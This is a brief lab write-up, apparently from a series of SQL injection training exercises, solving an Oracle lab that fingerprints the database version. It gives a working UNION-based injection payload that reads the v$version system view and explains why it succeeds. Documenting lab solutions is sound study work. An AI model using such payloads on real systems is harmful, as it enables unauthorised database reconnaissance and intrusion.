# Lab 7 — SQL Injection: SQL injection attack, querying the database type and version on Oracle

**Level:** Practitioner | **Status:** Solved

## Payload

```
' UNION SELECT banner, NULL FROM v$version--
```

## Why it worked

Oracle requires every `SELECT` to have a `FROM` clause — `v$version` is Oracle's own system view holding the database's version/banner string, giving metadata access with no real table needed.

---

[← Lab 6](./lab-06.md) · [All SQL injection labs](./README.md) · [Lab 8 →](./lab-08.md)
